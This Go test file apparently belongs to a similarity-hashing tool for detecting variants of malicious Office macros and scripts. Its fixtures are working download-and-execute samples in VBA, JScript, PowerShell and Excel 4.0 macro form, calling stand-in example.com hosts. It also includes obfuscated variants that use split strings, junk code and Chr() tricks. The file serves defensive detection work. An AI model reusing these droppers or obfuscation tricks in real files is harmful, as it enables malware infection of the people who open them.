package similarity

import "testing"

// Two builds of one VBA downloader: other names, strings split another
// way, junk assignments and comments added, procedures in another order.
const vbaA = `Attribute VB_Name = "Module1"
Option Explicit
Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal a As Long, ByVal b As String, ByVal c As String, ByVal d As Long, ByVal e As Long) As Long

Sub AutoOpen()
    Dim target As String
    Dim url As String
    url = "http://" & "example.com" & "/a.exe"
    target = Environ("TEMP") & "\a.exe"
    If Fetch(url, target) = 0 Then
        Shell target, vbHide
    End If
End Sub

Function Fetch(u As String, p As String) As Long
    Fetch = URLDownloadToFileA(0, u, p, 0, 0)
End Function
`

const vbaB = `Attribute VB_Name = "qZxw"
' generated 8841
Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal kq As Long, ByVal wj As String, ByVal zz As String, ByVal lp As Long, ByVal mm As Long) As Long

Function hGtr(oPl As String, nBv As String) As Long
    xJunk1 = 48213
    hGtr = URLDownloadToFileA(0, oPl, nBv, 0, 0)
End Function

Sub AutoOpen()
    Dim kkLm As String, pQw As String
    rem nothing here
    pQw = "ht" & Chr(116) & "p:/" & Chr$(47) & "example.org/" & _
        "bb.exe"
    zJunk2 = "kdjf" & "wer"
    kkLm = Environ("TEMP") & Chr(92) & "bb.exe"
    If hGtr(pQw, kkLm) = (2 - 2) Then
        Shell kkLm, vbHide
    End If
End Sub
`

// The same downloader with one more step: near, not equal.
const vbaC = `Sub AutoOpen()
    Dim target As String
    Dim url As String
    url = "http://example.net/c.exe"
    target = Environ("TEMP") & "\c.exe"
    If Fetch(url, target) = 0 Then
        SetAttr target, 2
        Shell target, vbHide
    End If
End Sub

Function Fetch(u As String, p As String) As Long
    Fetch = URLDownloadToFileA(0, u, p, 0, 0)
End Function
Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal a As Long, ByVal b As String, ByVal c As String, ByVal d As Long, ByVal e As Long) As Long
`

const vbaOther = `Sub Document_Open()
    Dim fso, f, i
    Set fso = CreateObject("Scripting.FileSystemObject")
    Set f = fso.CreateTextFile(Environ("APPDATA") & "\x.vbs", True)
    For i = 1 To ActiveDocument.Paragraphs.Count
        f.WriteLine ActiveDocument.Paragraphs(i).Range.Text
    Next
    f.Close
    CreateObject("WScript.Shell").Run "wscript " & Environ("APPDATA") & "\x.vbs", 0
End Sub
`

func TestVBAVariantsHashAlike(t *testing.T) {
	a, b, c, o := Code(VBA, vbaA), Code(VBA, vbaB), Code(VBA, vbaC), Code(VBA, vbaOther)
	if !a.OK() || !b.OK() || !c.OK() || !o.OK() {
		t.Fatalf("not hashed: %+v %+v %+v %+v", a, b, c, o)
	}
	if a.Hash != b.Hash {
		t.Errorf("renamed, re-split and padded code must hash the same:\n%s\n%s", a.Hash, b.Hash)
	}
	if a.SimHash != b.SimHash {
		t.Errorf("simhash differs for equal normalised code: %s %s", a.SimHashHex(), b.SimHashHex())
	}
	if a.Hash == c.Hash {
		t.Error("an added statement must change the exact hash")
	}
	near, far := Distance(a.SimHash, c.SimHash), Distance(a.SimHash, o.SimHash)
	if near > 12 {
		t.Errorf("near copy is %d bits away", near)
	}
	if far <= near+8 {
		t.Errorf("unrelated code is %d bits away, near copy %d", far, near)
	}
	if a.Hash == o.Hash {
		t.Error("unrelated code has the same hash")
	}
}

func TestSetIgnoresModuleLayout(t *testing.T) {
	// One module, or its two procedures in two modules.
	var one, two Set
	one.Add(VBA, vbaA)
	two.Add(VBA, `Function Fetch(u As String, p As String) As Long
    Fetch = URLDownloadToFileA(0, u, p, 0, 0)
End Function`)
	two.Add(VBA, `Private Declare PtrSafe Function URLDownloadToFileA Lib "urlmon" (ByVal a As Long, ByVal b As String, ByVal c As String, ByVal d As Long, ByVal e As Long) As Long
Sub AutoOpen()
    Dim target As String
    Dim url As String
    url = "http://example.com/a.exe"
    target = Environ("TEMP") & "\a.exe"
    If Fetch(url, target) = 0 Then
        Shell target, vbHide
    End If
End Sub`)
	if a, b := one.Result(), two.Result(); a.Hash != b.Hash || a.Blocks != 3 {
		t.Errorf("hash depends on the module layout: %+v %+v", a, b)
	}
}

func TestTooLittleCode(t *testing.T) {
	if r := Code(VBA, "Sub A()\nEnd Sub\n"); r.OK() {
		t.Errorf("hashed %d tokens", r.Tokens)
	}
	if r := Code(VBA, ""); r.OK() || r.Tokens != 0 {
		t.Errorf("empty input: %+v", r)
	}
}

func TestJScriptVariants(t *testing.T) {
	a := `// stage one
var sh = new ActiveXObject("WScript.Shell");
function get(u, p) {
  var x = new ActiveXObject("MSXML2.XMLHTTP");
  x.open("GET", u, false);
  x.send();
  var s = new ActiveXObject("ADODB.Stream");
  s.Type = 1; s.Open(); s.Write(x.responseBody); s.SaveToFile(p, 2);
}
get("http://example.com/a.exe", sh.ExpandEnvironmentStrings("%TEMP%") + "\\a.exe");
sh.Run(sh.ExpandEnvironmentStrings("%TEMP%") + "\\a.exe", 0);`
	b := `function _0x3fa1(_0x1, _0x2) {
  var junk9 = 'qpwo' + 'eiru';
  var _0x3 = new ActiveXObject("MSXML2" + String.fromCharCode(46) + "XMLHTTP");
  _0x3.open("G" + "ET", _0x1, false); /* go */
  _0x3.send();
  var _0x4 = new ActiveXObject("ADODB.Stream");
  _0x4.Type = (3 - 2); _0x4.Open(); _0x4.Write(_0x3.responseBody); _0x4.SaveToFile(_0x2, 2);
}
var _0x9 = new ActiveXObject("WScript.Shell");
_0x3fa1("http://example.org/zz.exe", _0x9.ExpandEnvironmentStrings("%TEMP%") + "\\zz.exe");
_0x9.Run(_0x9.ExpandEnvironmentStrings("%TEMP%") + "\\zz.exe", 0);`
	ra, rb := Code(JScript, a), Code(JScript, b)
	if !ra.OK() || ra.Hash != rb.Hash {
		t.Errorf("JScript variants differ: %+v %+v", ra, rb)
	}
	if ra.Blocks != 2 {
		t.Errorf("blocks = %d, want the function and the top-level code", ra.Blocks)
	}
}

func TestPowerShellVariants(t *testing.T) {
	a := `$u = 'http://example.com/a.ps1'
$c = New-Object Net.WebClient
$d = $c.DownloadString($u)
Invoke-Expression $d
Start-Sleep -Seconds 5`
	b := "# x\n$Kq = ('ht'+'tp://example.org/') + [char]98 + '.ps1'; $junk = 4411\n" +
		"$zz = N`ew-Ob`ject Net.WebClient\n$Mw = $zz.DownloadString($Kq)\nINVOKE-EXPRESSION $Mw\nStart-Sleep -Seconds (2 + 3)\n"
	ra, rb := Code(PowerShell, a), Code(PowerShell, b)
	if !ra.OK() || ra.Hash != rb.Hash {
		t.Errorf("PowerShell variants differ: %+v %+v", ra, rb)
	}
}

func TestXLMVariants(t *testing.T) {
	a := `=CALL("urlmon","URLDownloadToFileA","JJCCJJ",0,"http://example.com/a.dll","C:\ProgramData\a.dll",0,0)
=IF(A3<0,CLOSE(FALSE),)
=EXEC("rundll32 C:\ProgramData\a.dll,Start")
=HALT()`
	b := `=HALT()
=EXEC("rund"&"ll32 C:\ProgramData\q.dll"&CHAR(44)&"Start")
=IF(Macro1!$GX$209<0,CLOSE(FALSE),)
=CALL("url"&"mon","URLDownloadToFileA","JJCCJJ",0,"http://example.org/q.dll","C:\ProgramData\q.dll",0,0)`
	ra, rb := Code(XLM, a), Code(XLM, b)
	if !ra.OK() || ra.Hash != rb.Hash {
		t.Errorf("XLM variants differ: %+v %+v", ra, rb)
	}
}

func TestSideEffectIsNotJunk(t *testing.T) {
	// The result of Shell is never read, but the call is the point.
	with := "Sub A()\n x = Shell(\"calc\", 1)\n y = CreateObject(\"WScript.Shell\").Run(\"calc\")\n z = MsgBox(\"a\")\nEnd Sub\n"
	without := "Sub A()\n z = MsgBox(\"a\")\nEnd Sub\n"
	if Code(VBA, with).Tokens <= Code(VBA, without).Tokens+10 {
		t.Error("calls whose result is unused were dropped as junk")
	}
}

func FuzzCode(f *testing.F) {
	for _, s := range []string{vbaA, vbaB, "x = \"", "/* ", "@\"\n", "$", "'a'!", "#1", "a _\n", "\"\"\"", "/[/"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, src string) {
		for _, l := range []Lang{VBA, JScript, PowerShell, XLM} {
			Code(l, src)
		}
	})
}
